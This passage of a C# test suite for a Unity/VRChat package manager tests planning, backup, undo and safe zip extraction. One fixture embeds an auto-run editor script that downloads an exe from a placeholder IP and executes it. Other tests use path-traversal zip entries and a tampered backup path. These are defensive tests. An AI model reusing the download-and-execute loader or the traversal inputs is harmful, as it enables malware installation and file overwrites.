        File.WriteAllText(Path.Combine(proj, "Assets", "Sub", "a.txt"), "hello");
        File.WriteAllText(Path.Combine(proj, "Packages", "manifest.json"), "{}");
        File.WriteAllText(Path.Combine(proj, "Library", "x", "big.bin"), "cache");
        File.WriteAllText(Path.Combine(proj, "Temp", "t.txt"), "tmp");
        // a junction pointing outside the project
        var outside = Path.Combine(root, "bk", "Outside");
        Directory.CreateDirectory(outside);
        File.WriteAllText(Path.Combine(outside, "secret.txt"), "not ours");
        var link = Path.Combine(proj, "Assets", "Link");
        var mk = System.Diagnostics.Process.Start(new System.Diagnostics.ProcessStartInfo("cmd.exe") { ArgumentList = { "/c", "mklink", "/J", link, outside }, UseShellExecute = false, RedirectStandardOutput = true, CreateNoWindow = true });
        mk.WaitForExit();
        Ok(Directory.Exists(Path.Combine(link)), "junction made");

        Ok(ProjectBackup.TargetProblem(proj, Path.Combine(proj, "b.zip")) != null, "inside the project refused");
        Ok(ProjectBackup.TargetProblem(proj, Path.Combine(proj + "2", "b.zip")) == null, "a sibling with a longer name is fine");

        var zip = Path.Combine(root, "bk", "out", "MyProject.zip");
        long last = -1, all = 0;
        var r = ProjectBackup.Make(proj, zip, (d, n) => { last = d; all = n; });
        using (var z = System.IO.Compression.ZipFile.OpenRead(zip))
        {
            var names = z.Entries.Select(e => e.FullName).ToList();
            Ok(names.Contains("MyProject/Assets/Sub/a.txt") && names.Contains("MyProject/Packages/manifest.json"), "project files in: " + string.Join(", ", names));
            Ok(!names.Any(n => n.Contains("/Library/") || n.Contains("/Temp/")), "Library and Temp left out");
            Ok(!names.Any(n => n.Contains("secret")), "the junction not followed");
            Ok(names.Contains("MyProject/ProjectSettings/Empty/"), "empty folder kept");
            Ok(names.Count == 3 && r.Files == 2 && r.Links == 1, "counts: " + names.Count + " " + r.Files + " " + r.Links);
        }
        Ok(last == all && all == 7, "progress reaches the end: " + last + "/" + all);
        Ok(Directory.GetFiles(Path.GetDirectoryName(zip)).Length == 1, "no part file left");
        Ok(File.Exists(Path.Combine(outside, "secret.txt")), "outside untouched");

        // stopped: nothing at the target, no part file
        var zip2 = Path.Combine(root, "bk", "out2", "Stopped.zip");
        using (var stop = new System.Threading.CancellationTokenSource())
        {
            stop.Cancel();
            bool threw = false;
            try { ProjectBackup.Make(proj, zip2, null, stop.Token); } catch (OperationCanceledException) { threw = true; }
            Ok(threw, "stop throws");
        }
        Ok(!Directory.Exists(Path.GetDirectoryName(zip2)) || Directory.GetFiles(Path.GetDirectoryName(zip2)).Length == 0, "stopped: nothing left");
        Directory.Delete(link);
    }

    static void Repos()
    {
        Uri u;
        Ok(OwnRepos.AddressProblem("http://example.com/index.json", out u) != null, "http refused");
        Ok(OwnRepos.AddressProblem("https://user:pw@example.com/index.json", out u) != null, "user info refused");
        Ok(OwnRepos.AddressProblem("vcc://vpm/addRepo?url=https://x", out u) != null, "vcc:// not taken yet");
        Ok(OwnRepos.AddressProblem("file:///C:/x.json", out u) != null, "file refused");
        Ok(OwnRepos.AddressProblem(" https://example.com/index.json ", out u) == null && u.AbsoluteUri == "https://example.com/index.json", "https taken");

        // preview: what it offers, what it shares, and VRChat names skipped
        var used = new Fake(); used.Add("com.test.shared", "1.0.0", Pkg("com.test.shared", "1.0.0"));
        var existing = Two(used, null);
        var offer = new Fake();
        offer.Add("com.test.shared", "2.0.0", Pkg("com.test.shared", "2.0.0"));
        offer.Add("com.test.fresh", "1.0.0", Pkg("com.test.fresh", "1.0.0"));
        offer.Add("com.vrchat.base", "9.9.9", Pkg("com.vrchat.base", "9.9.9"));
        var bytes = System.Text.Encoding.UTF8.GetBytes(offer.Listing("repo.new"));
        var look = OwnRepos.Preview(bytes, "https://new.invalid/index.json", existing);
        Ok(look.Newest.Count == 2, "two packages offered (the VRChat name skipped): " + look.Newest.Count);
        Ok(look.Shared.Count == 1 && look.Shared[0].Contains("com.test.shared") && look.Shared[0].Contains("Repo A"), "shared name named: " + string.Join("; ", look.Shared));
        Ok(look.Repo.Problems.Any(p => p.Contains("com.vrchat.base")), "the skip is said");

        // added: in the catalog as our own; taken out: gone, listing file too
        var paths = new AppPaths { VccFolder = null, DataFolder = Path.Combine(root, "repos") };
        OwnRepos.Add(paths, "https://new.invalid/index.json", look.Repo.Name, bytes);
        var cat = Catalog.Load(paths);
        var r = cat.Repos.FirstOrDefault(x => x.Url == "https://new.invalid/index.json");
        Ok(r != null && r.Own && cat.Versions("com.test.fresh").Count == 1, "loaded as our own");
        OwnRepos.Remove(paths, "https://new.invalid/index.json");
        var cat2 = Catalog.Load(paths);
        Ok(!cat2.Repos.Any(x => x.Url == "https://new.invalid/index.json") && cat2.Versions("com.test.fresh").Count == 0, "taken out");
        Ok(!File.Exists(Path.Combine(paths.ListingsFolder, Listings.FileFor("https://new.invalid/index.json"))), "its list file removed");

        // Haetae's own listing is built in: there before anything is fetched (no problem shown), its packages once its list is here
        var hb = cat2.Repos.Where(x => x.Builtin).ToList();
        Ok(hb.Count == 1 && hb[0].Url == Haetae.VpmManifest.HaetaeListing && hb[0].Problems.Count == 0 && !hb[0].Own, "Haetae's listing built in, quiet until fetched");
        var hf = new Fake(); hf.Add(Catalog.HaetaePackage, "0.1.0", Pkg(Catalog.HaetaePackage, "0.1.0"));
        Directory.CreateDirectory(paths.ListingsFolder);
        File.WriteAllText(Path.Combine(paths.ListingsFolder, Listings.FileFor(Haetae.VpmManifest.HaetaeListing)), hf.Listing("dev.rerac.haetae.vpm"));
        var cat3 = Catalog.Load(paths);
        Ok(cat3.Versions(Catalog.HaetaePackage).Count == 1 && cat3.Versions(Catalog.HaetaePackage)[0].Repo.Builtin, "Haetae offered from the built-in listing");
        // added by the user too: only once, as theirs
        OwnRepos.Add(paths, Haetae.VpmManifest.HaetaeListing, "Project Haetae", System.Text.Encoding.UTF8.GetBytes(hf.Listing("dev.rerac.haetae.vpm")));
        var cat4 = Catalog.Load(paths);
        Ok(cat4.Repos.Count(x => OwnRepos.Same(x.Url, Haetae.VpmManifest.HaetaeListing)) == 1 && !cat4.Repos.Any(x => x.Builtin), "not twice when the user added it");
    }
    static void Stop()
    {
        var paths = new AppPaths { DataFolder = Path.Combine(root, "stop-data"), VccFolder = Path.Combine(root, "no-vcc") };
        var pv = new PackageVersion { Name = "com.example.stop", Version = SemVer.Parse("1.0.0"), Zip = "https://example.invalid/stop.zip" };
        var plan = new Plan { Target = pv.Name };
        plan.Steps.Add(new PlanStep { Package = pv, Direct = true });

        // stopped during the fetch: Prepare gives up with OperationCanceledException instead of a result
        var cts = new System.Threading.CancellationTokenSource();
        var o = new InstallOptions { Paths = paths, Cancel = cts.Token, Fetch = _ => { cts.Cancel(); return new VpmFetch.Got { Zip = new byte[0] }; } };
        bool threw = false;
        try { Installer.Prepare(plan, o); } catch (OperationCanceledException) { threw = true; }
        Ok(threw, "Prepare stops");

        // a failure while stopped is a stop, not a package error
        cts = new System.Threading.CancellationTokenSource();
        o = new InstallOptions { Paths = paths, Cancel = cts.Token, Fetch = _ => { cts.Cancel(); throw new IOException("connection reset"); } };
        threw = false;
        try { Installer.Prepare(plan, o); } catch (OperationCanceledException) { threw = true; }
        Ok(threw, "an error after a stop is still a stop");

        // not stopped: a fetch error stays the package's error
        o = new InstallOptions { Paths = paths, Fetch = _ => throw new IOException("connection reset") };
        var r = Installer.Prepare(plan, o);
        Ok(r.Count == 1 && r[0].Error == "connection reset", "error kept when not stopped");

        // lists: stopped before the first one, nothing is written
        cts = new System.Threading.CancellationTokenSource();
        cts.Cancel();
        threw = false;
        try { Listings.Refresh(paths, new[] { new Repository { Name = "x", Url = "https://example.invalid/index.json" } }, null, null, cts.Token); }
        catch (OperationCanceledException) { threw = true; }
        Ok(threw, "Refresh stops");
        Ok(!Directory.Exists(paths.ListingsFolder) || !Directory.EnumerateFiles(paths.ListingsFolder).Any(), "no list written");
    }

    /// <summary>Reads this PC's VCC data (read only) and prints counts, to see real listings parse.</summary>
    static int Survey()
    {
        var paths = new AppPaths();
        var sw = System.Diagnostics.Stopwatch.StartNew();
        var cat = Catalog.Load(paths);
        Console.WriteLine("repos " + cat.Repos.Count + ", packages " + cat.Names.Count() + ", versions " + cat.Repos.Sum(r => r.Count) + ", " + sw.ElapsedMilliseconds + " ms");
        foreach (var r in cat.Repos.Where(r => r.Problems.Count > 0)) Console.WriteLine("  " + r + ": " + string.Join(" / ", r.Problems.Take(2)));
        Console.WriteLine("shared names " + cat.SharedNames.Count + (cat.SharedNames.Count > 0 ? ": " + string.Join(", ", cat.SharedNames.Keys.Take(5)) : ""));
        int n = 0;
        foreach (var p in Projects.All(paths))
        {
            var s = ProjectState.Load(p);
            Console.WriteLine("project " + (++n) + ": exists=" + s.Exists + " vpm=" + s.IsVpm + " unity=" + s.UnityVersion + " installed=" + s.Installed.Count + (s.Problem != null ? " problem=" + s.Problem : ""));
            foreach (var ip in s.Installed.Values)
            {
                var latest = cat.Latest(ip.Name);
                if (latest == null || ip.Version == null || latest.Version <= ip.Version) continue;
                // plan only: nothing is fetched or written
                var plan = Planner.ForInstall(cat, s, ip.Name, latest.Version);
                Console.WriteLine("    update " + ip.Name + " " + ip.Version + " → " + latest.Version + ": " +
                    (plan.Ok ? string.Join(", ", plan.Steps.Select(x => x.Package.ToString())) : "ERR " + string.Join("; ", plan.Errors)));
            }
        }
        return 0;
    }

    static void Run(string name, Action t)
    {
        try { t(); passed++; Console.WriteLine("ok   " + name); }
        catch (Exception e) { failed++; Console.WriteLine("FAIL " + name + ": " + e.Message); }
    }

    static void Ok(bool c, string what) { if (!c) throw new Exception(what); }

    static void Throws(Action a, string what, string contains = null)
    {
        try { a(); }
        catch (Exception e)
        {
            if (contains != null && !e.Message.Contains(contains)) throw new Exception(what + " (wrong error: " + e.Message + ")");
            return;
        }
        throw new Exception(what + " (no error)");
    }

    // ---- versions

    static void Versions()
    {
        Ok(SemVer.Parse("1.0.0-beta") < SemVer.Parse("1.0.0"), "pre < release");
        Ok(SemVer.Parse("1.0.0-beta.2") < SemVer.Parse("1.0.0-beta.10"), "numeric pre ids");
        Ok(SemVer.Parse("1.0.0-alpha") < SemVer.Parse("1.0.0-alpha.1"), "shorter pre first");
        Ok(SemVer.Parse("1.10.0") > SemVer.Parse("1.9.9"), "numeric minor");
        Ok(SemVer.Parse("1.2.3+build") == SemVer.Parse("1.2.3"), "build ignored");
        Ok(!SemVer.TryParse("1.2", out _) && !SemVer.TryParse("1.2.3.4", out _) && !SemVer.TryParse("01x.2.3", out _) && !SemVer.TryParse("1.2.3-", out _), "bad versions refused");
    }

    static bool Sat(string range, string v) => VersionRange.Parse(range).Satisfies(SemVer.Parse(v));

    static void Ranges()
    {
        Ok(Sat("1.2.3", "1.2.3") && Sat("1.2.3", "2.0.0") && !Sat("1.2.3", "1.2.2"), "bare = minimum (VPM)");
        Ok(Sat("=1.2.3", "1.2.3") && !Sat("=1.2.3", "1.2.4"), "=");
        Ok(Sat("^1.2.3", "1.9.9") && !Sat("^1.2.3", "2.0.0") && !Sat("^1.2.3", "1.2.2"), "^");
        Ok(Sat("^0.2.3", "0.2.9") && !Sat("^0.2.3", "0.3.0"), "^0.x");
        Ok(Sat("~1.2.3", "1.2.9") && !Sat("~1.2.3", "1.3.0"), "~");
        Ok(Sat("1.x", "1.5.0") && !Sat("1.x", "2.0.0") && Sat("1.2", "1.2.7") && !Sat("1.2", "1.3.0"), "x-ranges");
        Ok(Sat(">=1.0.0 <2.0.0", "1.5.0") && !Sat(">=1.0.0 <2.0.0", "2.0.0") && Sat(">= 1.0.0", "1.0.0"), "and");
        Ok(Sat("1.0.0 - 1.5.0", "1.5.0") && !Sat("1.0.0 - 1.5.0", "1.5.1"), "hyphen");
        Ok(Sat("^1.0.0 || ^3.0.0", "3.1.0") && !Sat("^1.0.0 || ^3.0.0", "2.0.0"), "or");
        Ok(Sat("*", "0.0.1") && Sat("", "9.9.9"), "any");
        Ok(!VersionRange.TryParse(">=abc", out _) && !VersionRange.TryParse("1.2.3.4", out _), "bad ranges refused");
    }

    // ---- fixtures

    static byte[] Zip(Dictionary<string, string> files, Action<ZipArchive> extra = null)
    {
        var ms = new MemoryStream();
        using (var za = new ZipArchive(ms, ZipArchiveMode.Create, true))
        {
            foreach (var kv in files)
            {
                var e = za.CreateEntry(kv.Key);
                using (var w = new StreamWriter(e.Open(), new UTF8Encoding(false))) w.Write(kv.Value);
            }
            extra?.Invoke(za);
        }
        return ms.ToArray();
    }

    static byte[] Pkg(string name, string version, string deps = "{}", string script = null)
    {
        var files = new Dictionary<string, string>
        {
            ["package.json"] = "{\"name\":\"" + name + "\",\"version\":\"" + version + "\",\"displayName\":\"" + name + "\",\"vpmDependencies\":" + deps + "}",
            ["package.json.meta"] = "fileFormatVersion: 2\nguid: " + Guid.NewGuid().ToString("N") + "\n",
            ["Runtime/Thing.cs"] = "namespace T { public class Thing { public int X = 1; } }\n",
        };
        if (script != null) files["Editor/Setup.cs"] = script;
        return Zip(files);
    }

    const string EvilScript =
        "using UnityEditor; using System.Diagnostics; using System.Net;\n" +
        "[InitializeOnLoad] static class Setup { static Setup() {\n" +
        "  new WebClient().DownloadFile(\"http://203.0.113.7/a.exe\", System.IO.Path.GetTempPath() + \"a.exe\");\n" +
        "  Process.Start(\"cmd.exe\", \"/c start %TEMP%\\\\a.exe\"); } }\n";

    sealed class Fake
    {
        public readonly Dictionary<string, byte[]> Zips = new Dictionary<string, byte[]>();
        public readonly List<string> Versions = new List<string>();   // listing JSON pieces per package
        public readonly Dictionary<string, List<string>> ByName = new Dictionary<string, List<string>>();

        public void Add(string name, string version, byte[] zip, string deps = "{}", string unity = null, string shaOverride = null, string extra = null)
        {
            Zips[name + "@" + version] = zip;
            var sha = shaOverride ?? VpmFetch.Sha256Hex(zip);
            var v = "\"" + version + "\":{\"name\":\"" + name + "\",\"version\":\"" + version + "\",\"displayName\":\"" + name + "\",\"url\":\"https://example.invalid/" + name + "-" + version + ".zip\",\"zipSHA256\":\"" + sha + "\",\"vpmDependencies\":" + deps + (unity != null ? ",\"unity\":\"" + unity + "\"" : "") + (extra != null ? "," + extra : "") + "}";
            if (!ByName.ContainsKey(name)) ByName[name] = new List<string>();
            ByName[name].Add(v);
        }

        public string Listing(string id) => "{\"name\":\"" + id + "\",\"id\":\"" + id + "\",\"url\":\"https://example.invalid/" + id + ".json\",\"packages\":{" +
            string.Join(",", ByName.Select(kv => "\"" + kv.Key + "\":{\"versions\":{" + string.Join(",", kv.Value) + "}}")) + "}}";

        public Catalog Catalog(bool official = false, bool vrchatOfficial = false)
        {
            var c = new Catalog();
            c.AddListingText(Listing("test.repo"), "Test repo", "https://example.invalid/test.json", official, vrchatOfficial: vrchatOfficial);
            c.Finish();
            return c;
        }

        public VpmFetch.Got Fetch(PackageVersion p) => new VpmFetch.Got { Zip = Zips[p.Name + "@" + p.Version], From = "test:" + p.Name };
    }

    static Fake Standard()
    {
        var f = new Fake();
        f.Add("com.test.b", "1.0.0", Pkg("com.test.b", "1.0.0"));
        f.Add("com.test.b", "1.1.0", Pkg("com.test.b", "1.1.0"));
        f.Add("com.test.b", "2.0.0-beta", Pkg("com.test.b", "2.0.0-beta"));
        f.Add("com.test.a", "1.0.0", Pkg("com.test.a", "1.0.0", "{\"com.test.b\":\"1.0.0\"}"), "{\"com.test.b\":\"1.0.0\"}");
        f.Add("com.test.c", "1.0.0", Pkg("com.test.c", "1.0.0", "{\"com.test.b\":\">=1.1.0\"}"), "{\"com.test.b\":\">=1.1.0\"}");
        f.Add("com.test.new", "1.0.0", Pkg("com.test.new", "1.0.0"), unity: "2023.1");
        f.Add("com.test.evil", "1.0.0", Pkg("com.test.evil", "1.0.0", script: EvilScript));
        return f;
    }

    static int projectCount;
    static string NewProject(string unity = "2022.3.22f1", string manifest = null, params (string name, string version, string deps)[] installed)
    {
        var p = Path.Combine(root, "proj" + (++projectCount));
        Directory.CreateDirectory(Path.Combine(p, "Assets"));
        Directory.CreateDirectory(Path.Combine(p, "Packages"));
        Directory.CreateDirectory(Path.Combine(p, "ProjectSettings"));
        File.WriteAllText(Path.Combine(p, "ProjectSettings", "ProjectVersion.txt"), "m_EditorVersion: " + unity + "\n");
        var locked = new JsonObject();
        var deps = new JsonObject();
        foreach (var (name, version, d) in installed)
        {
            var dir = Path.Combine(p, "Packages", name);
            Directory.CreateDirectory(dir);
            File.WriteAllText(Path.Combine(dir, "package.json"), "{\"name\":\"" + name + "\",\"version\":\"" + version + "\",\"vpmDependencies\":" + (d ?? "{}") + "}");
            File.WriteAllText(Path.Combine(dir, "marker.txt"), "original " + version);
            locked[name] = new JsonObject { ["version"] = version, ["dependencies"] = JsonNode.Parse(d ?? "{}") };
            deps[name] = new JsonObject { ["version"] = version };
        }
        File.WriteAllText(Path.Combine(p, "Packages", "vpm-manifest.json"), manifest ?? new JsonObject { ["dependencies"] = deps, ["locked"] = locked }.ToJsonString());
        return p;
    }

    static InstallOptions Opts(Fake f) => new InstallOptions { Paths = new AppPaths { VccFolder = null, DataFolder = Path.Combine(root, "data" + projectCount) }, Fetch = f.Fetch };

    // ---- catalog / planner

    static void OfficialNames()
    {
        var f = new Fake();
        f.Add("com.vrchat.base", "9.9.9", Pkg("com.vrchat.base", "9.9.9"));
        f.Add("com.test.ok", "1.0.0", Pkg("com.test.ok", "1.0.0"));
        var c = f.Catalog(official: false);
        Ok(c.Versions("com.vrchat.base").Count == 0, "VRChat name from a user repo is skipped");
        Ok(c.Versions("com.test.ok").Count == 1, "others kept");
        Ok(c.Repos[0].Problems.Any(x => x.Contains("com.vrchat.base")), "the skip is reported");

        // Haetae's name: only from Haetae's own listing, not from any other (VRChat's curated one included); its old name from none
        var h = new Fake();
        h.Add("dev.rerac.haetae", "9.0.0", Pkg("dev.rerac.haetae", "9.0.0"));
        h.Add("com.haetae.editor", "9.0.0", Pkg("com.haetae.editor", "9.0.0"));
        foreach (var (url, official) in new[] { ("https://example.invalid/test.json", false), ("https://example.invalid/test.json", true), ("https://haetae.rerac.dev.evil.example/index.json", false) })
        {
            var other = new Catalog();
            other.AddListingText(h.Listing("x"), "Other", url, official);
            other.Finish();
            Ok(other.Versions("dev.rerac.haetae").Count == 0 && other.Repos[0].Problems.Any(x => x.Contains("haetae.rerac.dev")), "Haetae's name skipped from " + url + (official ? " (built-in)" : ""));
        }
        var own = new Catalog();
        own.AddListingText(h.Listing("x"), "Project Haetae", "https://haetae.rerac.dev/index.json", false);
        own.Finish();
        Ok(own.Versions("dev.rerac.haetae").Count == 1, "Haetae from haetae.rerac.dev is taken");
        Ok(own.Versions("com.haetae.editor").Count == 0, "Haetae's old name is taken from nowhere");
    }

    static void PlanFresh()
    {
        var f = Standard();
        var proj = ProjectState.Load(NewProject());
        var plan = Planner.ForInstall(f.Catalog(), proj, "com.test.a");
        Ok(plan.Ok, "plan ok: " + string.Join("; ", plan.Errors));
        Ok(plan.Steps.Count == 2 && plan.Steps[0].Package.Name == "com.test.b" && plan.Steps[1].Package.Name == "com.test.a", "b then a: " + string.Join(", ", plan.Steps.Select(s => s.Package)));
        Ok(plan.Steps[0].Package.Version.ToString() == "1.1.0", "newest release of b, not the beta");
        Ok(plan.Steps[1].Direct && !plan.Steps[0].Direct, "only a is direct");
    }

    static void PlanKeeps()
    {
        var f = Standard();
        var proj = ProjectState.Load(NewProject(installed: ("com.test.b", "1.0.0", null)));
        var plan = Planner.ForInstall(f.Catalog(), proj, "com.test.a");
        Ok(plan.Ok && plan.Steps.Count == 1 && plan.Steps[0].Package.Name == "com.test.a", "installed b 1.0.0 fits a's need");
        var plan2 = Planner.ForInstall(f.Catalog(), proj, "com.test.c");
        Ok(plan2.Ok && plan2.Steps.Count == 2 && plan2.Steps[0].Package.Version.ToString() == "1.1.0", "c needs b >= 1.1.0: b is updated");
    }

    static void PlanConflict()
    {
        var f = Standard();
        // an installed package pins b to exactly 1.0.0; c wants >= 1.1.0
        var proj = ProjectState.Load(NewProject(installed: new[] { ("com.test.b", "1.0.0", (string)null), ("com.test.pinner", "1.0.0", "{\"com.test.b\":\"=1.0.0\"}") }));
        var plan = Planner.ForInstall(f.Catalog(), proj, "com.test.c");
        Ok(!plan.Ok && plan.Errors.Any(e => e.Contains("com.test.b")), "conflict reported: " + string.Join("; ", plan.Errors));
        var missing = Planner.ForInstall(f.Catalog(), proj, "com.test.nothing");
        Ok(!missing.Ok, "unknown package");
        // a need the project breaks already (VCC allowed it) does not block other work, and is noted
        var broken = ProjectState.Load(NewProject(installed: new[] { ("com.test.b", "1.0.0", (string)null), ("com.test.old", "1.0.0", "{\"com.test.b\":\"=0.9.0\"}") }));
        var p3 = Planner.ForInstall(f.Catalog(), broken, "com.test.c");   // updates b to 1.1.0
        Ok(p3.Ok && p3.Notes.Any(n => n.Contains("지금도 맞지 않는")), "existing mismatch noted, not blocking: " + string.Join("; ", p3.Errors));
        // but a need that holds today and the update would break still blocks
        var holds = ProjectState.Load(NewProject(installed: new[] { ("com.test.b", "1.0.0", (string)null), ("com.test.old", "1.0.0", "{\"com.test.b\":\"1.0.x\"}") }));
        Ok(!Planner.ForInstall(f.Catalog(), holds, "com.test.c").Ok, "new break still blocks");
    }

    static void PlanUnity()
    {
        var f = Standard();
        var plan = Planner.ForInstall(f.Catalog(), ProjectState.Load(NewProject()), "com.test.new");
        Ok(!plan.Ok && plan.Errors[0].Contains("Unity"), "needs newer Unity: " + string.Join("; ", plan.Errors));
        var plan2 = Planner.ForInstall(f.Catalog(), ProjectState.Load(NewProject(unity: "2023.2.1f1")), "com.test.new");
        Ok(plan2.Ok, "fits newer Unity");
    }

    static void RemoveBlocked()
    {
        var proj = ProjectState.Load(NewProject(installed: new[] { ("com.test.b", "1.0.0", (string)null), ("com.test.a", "1.0.0", "{\"com.test.b\":\"1.0.0\"}") }));
        Ok(!Planner.ForRemove(proj, "com.test.b").Ok, "b is used by a");
        Ok(Planner.ForRemove(proj, "com.test.a").Ok, "a can go");
        Ok(Planner.ForRemove(proj, new[] { "com.test.b", "com.test.a" }).Ok, "b can go with a");
        Ok(!Planner.ForRemove(proj, new string[0]).Ok, "nothing picked");
    }

    static void LegacyCleanup()
    {
        var f = Standard();
        var asks = "\"legacyFolders\":{\"Assets\\\\OldSdk\":\"\",\"Assets/Gone\":\"\",\"../outside\":\"\",\"Assets\":\"\",\"C:/Windows\":\"\",\"Packages/com.test.b\":\"\",\"Assets/Linked/x\":\"\"},\"legacyFiles\":{\"Assets/old.cs\":\"\",\"Assets/keep.cs\":\"\"}";
        f.Add("com.test.legacy", "1.0.0", Pkg("com.test.legacy", "1.0.0"), extra: asks);
        var path = NewProject(installed: new[] { ("com.test.b", "1.0.0", (string)null) });
        Directory.CreateDirectory(Path.Combine(path, "Assets", "OldSdk", "Sub"));
        File.WriteAllText(Path.Combine(path, "Assets", "OldSdk", "Sub", "a.cs"), "old sdk");
        File.WriteAllText(Path.Combine(path, "Assets", "OldSdk.meta"), "meta");
        File.WriteAllText(Path.Combine(path, "Assets", "old.cs"), "old file");
        File.WriteAllText(Path.Combine(path, "Assets", "keep.cs"), "not ticked");
        var outside = Path.Combine(root, "legacy-outside");
        Directory.CreateDirectory(outside);
        File.WriteAllText(Path.Combine(outside, "precious.txt"), "never touched");
        var linked = Path.Combine(path, "Assets", "Linked");
        bool haveLink = false;
        try { Directory.CreateSymbolicLink(linked, outside); haveLink = true; } catch (Exception) { }
        if (!haveLink)
        {
            // a junction needs no rights
            var p = System.Diagnostics.Process.Start(new System.Diagnostics.ProcessStartInfo("cmd.exe", "/c mklink /J \"" + linked + "\" \"" + outside + "\"") { CreateNoWindow = true, UseShellExecute = false });
            p.WaitForExit();
            haveLink = Directory.Exists(linked);
        }
        Directory.CreateDirectory(Path.Combine(outside, "x"));

        var proj = ProjectState.Load(path);
        var plan = Planner.ForInstall(f.Catalog(), proj, "com.test.legacy");
        var offered = plan.Legacy.Select(x => x.Path).ToList();
        Ok(offered.SequenceEqual(new[] { "Assets/keep.cs", "Assets/old.cs", "Assets/OldSdk" }), "offers only safe existing paths: " + string.Join(", ", offered));
        Ok(plan.Legacy.First(x => x.Path == "Assets/OldSdk").Folder, "folder known as folder");
        Ok(plan.Notes.Count(n => n.Contains("../outside") || n.Contains("C:/Windows") || n.Contains("Packages/com.test.b") || n.EndsWith(": Assets")) == 4, "unsafe ones noted: " + string.Join(" | ", plan.Notes));
        Ok(!haveLink || plan.Notes.Any(n => n.Contains("Assets/Linked/x")), "path through a link refused");

        var o = Opts(f);
        var files = Installer.Prepare(plan, o);
        // a path the plan did not offer is refused even if asked for
        var sneaky = Opts(f); sneaky.Legacy.Add("../outside");
        try { Installer.Apply(ProjectState.Load(path), plan, files, sneaky); Ok(false, "unoffered path refused"); }
        catch (InvalidOperationException) { Ok(Directory.Exists(Path.Combine(path, "Assets", "OldSdk")) && !ProjectState.Load(path).Installed.ContainsKey("com.test.legacy"), "unoffered path refused, nothing changed"); }

        o.Legacy.AddRange(new[] { "Assets/OldSdk", "Assets/old.cs" });
        Installer.Apply(ProjectState.Load(path), plan, files, o);
        Ok(!Directory.Exists(Path.Combine(path, "Assets", "OldSdk")) && !File.Exists(Path.Combine(path, "Assets", "OldSdk.meta")) && !File.Exists(Path.Combine(path, "Assets", "old.cs")), "ticked ones gone with their meta");
        Ok(File.Exists(Path.Combine(path, "Assets", "keep.cs")), "unticked one kept");
        Ok(File.Exists(Path.Combine(outside, "precious.txt")) && Directory.Exists(Path.Combine(outside, "x")), "outside untouched");
        Ok(!Directory.GetDirectories(Path.Combine(path, "Packages"), ".haetaepm-*").Any(), "no hidden folders left");

        var last = Backups.Undoable(o.Paths, ProjectState.Load(path), out var why);
        Ok(last != null && last.Legacy.Count == 2, "backup records both: " + why);
        Backups.Undo(ProjectState.Load(path), last, o);
        Ok(File.ReadAllText(Path.Combine(path, "Assets", "OldSdk", "Sub", "a.cs")) == "old sdk" && File.Exists(Path.Combine(path, "Assets", "OldSdk.meta")) && File.ReadAllText(Path.Combine(path, "Assets", "old.cs")) == "old file", "undo brings them back");
        Ok(!ProjectState.Load(path).Installed.ContainsKey("com.test.legacy"), "and takes the package out");
        // undoing the undo takes them out again
        var again = Backups.Undoable(o.Paths, ProjectState.Load(path), out why);
        Backups.Undo(ProjectState.Load(path), again, o);
        Ok(!Directory.Exists(Path.Combine(path, "Assets", "OldSdk")) && ProjectState.Load(path).Installed.ContainsKey("com.test.legacy"), "redo removes them again");

        // a tampered backup can't be made to write outside
        var bad = Backups.Undoable(o.Paths, ProjectState.Load(path), out why);
        var rec = Path.Combine(bad.Dir, "change.json");
        File.WriteAllText(rec, File.ReadAllText(rec).Replace("\"legacyPlaced\":[", "\"legacyPlaced\":[\"../../evil\","));
        Ok(Backups.Undoable(o.Paths, ProjectState.Load(path), out why) == null, "tampered backup refused: " + why);
        if (haveLink) Directory.Delete(linked);
    }

    static void RemoveSeveral()
    {
        var path = NewProject(installed: new[] { ("com.test.b", "1.0.0", (string)null), ("com.test.a", "1.0.0", "{\"com.test.b\":\"1.0.0\"}"), ("com.test.c", "1.0.0", (string)null) });
        var o = Opts(new Fake());
        Installer.Remove(ProjectState.Load(path), Planner.ForRemove(ProjectState.Load(path), new[] { "com.test.a", "com.test.b" }), o);
        var after = ProjectState.Load(path);
        Ok(!after.Installed.ContainsKey("com.test.a") && !after.Installed.ContainsKey("com.test.b") && after.Installed.ContainsKey("com.test.c"), "a and b gone, c kept");
        Ok(!Directory.Exists(Path.Combine(path, "Packages", "com.test.a")) && !Directory.Exists(Path.Combine(path, "Packages", "com.test.b")), "both folders gone");
        var last = Backups.Undoable(o.Paths, after, out var why);
        Ok(last != null, "one undo for both: " + why);
        Backups.Undo(ProjectState.Load(path), last, o);
        var back = ProjectState.Load(path);
        Ok(back.Installed.ContainsKey("com.test.a") && back.Installed.ContainsKey("com.test.b") && Directory.Exists(Path.Combine(path, "Packages", "com.test.b")), "both back after one undo");
    }

    // ---- zip

    static void ZipTricks()
    {
        var dest = Path.Combine(root, "zipdest");
        var outside = Path.Combine(root, "evil.txt");
        var pj = new Dictionary<string, string> { ["package.json"] = "{}" };
        Dictionary<string, string> With(string n) { var d = new Dictionary<string, string>(pj); d[n] = "x"; return d; }
        var cases = new (string what, byte[] zip, string why)[]
        {
            ("climb", Zip(With("../evil.txt")), "이상한 경로"),
            ("climb mid", Zip(With("a/../../evil.txt")), "이상한 경로"),
            ("absolute", Zip(With("/evil.txt")), "절대 경로"),
            ("drive", Zip(With("C:evil.txt")), "절대 경로"),
            ("stream", Zip(With("a.txt:hidden")), "절대 경로"),
            ("device", Zip(With("Runtime/con.txt")), "장치 이름"),
            ("trailing dot", Zip(With("Runtime/x.")), "끝이 점"),
            ("dup case", Zip(new Dictionary<string, string> { ["package.json"] = "{}", ["A.txt"] = "1", ["a.txt"] = "2" }), "두 번"),
            ("no package.json", Zip(new Dictionary<string, string> { ["x/package.json"] = "{}" }), "package.json이 없"),
            ("symlink", Zip(pj, za => { var e = za.CreateEntry("link"); e.ExternalAttributes = unchecked((int)(0xA1FF << 16)); using (var w = new StreamWriter(e.Open())) w.Write("../../evil.txt"); }), "링크"),
        };
        foreach (var (what, zip, why) in cases)
        {
            var d = dest + "-" + what.Replace(' ', '_');
            Throws(() => SafeZip.Extract(zip, d), "refused: " + what, why);
        }
        Ok(!File.Exists(outside), "nothing written outside");
        Throws(() => SafeZip.Extract(Zip(new Dictionary<string, string> { ["package.json"] = "{}", ["big.bin"] = new string('a', 5000) }), dest + "-big", maxTotal: 1000), "size cap");
    }

    static void ZipNormal()
    {
        var d = Path.Combine(root, "zipok");
        SafeZip.Extract(Pkg("com.test.b", "1.0.0"), d);
